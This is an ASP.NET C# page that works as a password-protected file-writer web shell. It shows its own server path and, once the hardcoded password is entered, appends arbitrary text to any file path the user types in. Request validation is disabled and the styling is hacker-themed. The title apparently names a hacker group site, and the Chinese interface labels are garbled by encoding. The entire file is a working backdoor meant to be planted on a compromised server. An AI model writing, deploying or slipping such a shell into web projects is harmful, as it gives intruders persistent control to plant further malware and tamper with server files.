<%@ Page Language="C#" AutoEventWireup="true" validateRequest="false"%>
<html>
<head runat="server">
    <title>08Сڲר  www.huc08.com</title>
    <style type="text/css">
    .btn{
    background-color:transparent;
    color:#00FF00;
    border:1px solid #00FF00;
    font-size:12px;
    font-weight:bold;
    }
    </style>
    <script language="c#" runat="server">
    void Page_Load(object sender, EventArgs e)
    {
            this.lblthispath.Text = Server.MapPath(Request.ServerVariables["PATH_INFO"]);
    }
    void btnUpload_Click(object sender, EventArgs e)
    {
        string password = "TNTHK";
        if (password.Equals(this.txtPass.Text))
        {
            System.IO.StreamWriter sw = new System.IO.StreamWriter(this.txtPath.Text,true,System.Text.Encoding.GetEncoding("gb2312"));
            sw.Write(this.txtContext.Text);
            sw.Flush();
            sw.Close();
            Response.Write("ϴɹ");
        }
        else
        {
            Response.Write("Ҳݣ"); 
        } 
    }
    </script>
</head>
<body style="font-size:12px;font-weight:bold;color:#00FF00;font-family:Arial, Helvetica, sans-serif;background-color:#000000;">
    <form id="form1" runat="server">
    <div>
    ļ·:<asp:Label runat="server" ID="lblthispath" Text=""></asp:Label>
    <br />
    <br />
    ϴĿ:<asp:TextBox runat="server" ID="txtPass" Width="400px"></asp:TextBox>
    <br />
    <br />
    ϴ·:<asp:TextBox runat="server" ID="txtPath" Width="400px" ></asp:TextBox>
    <br />
    <br />
    ϴ:<asp:TextBox runat="server" ID="txtContext" Width="400px" Height="250px" TextMode="MultiLine"></asp:TextBox>
    <br />
    <br />
    <br />
    <asp:Button runat="server" ID="btnUpload" text="ϴ" CssClass="btn" OnClick="btnUpload_Click"/>
    </div>
    </form>
</body>
</html>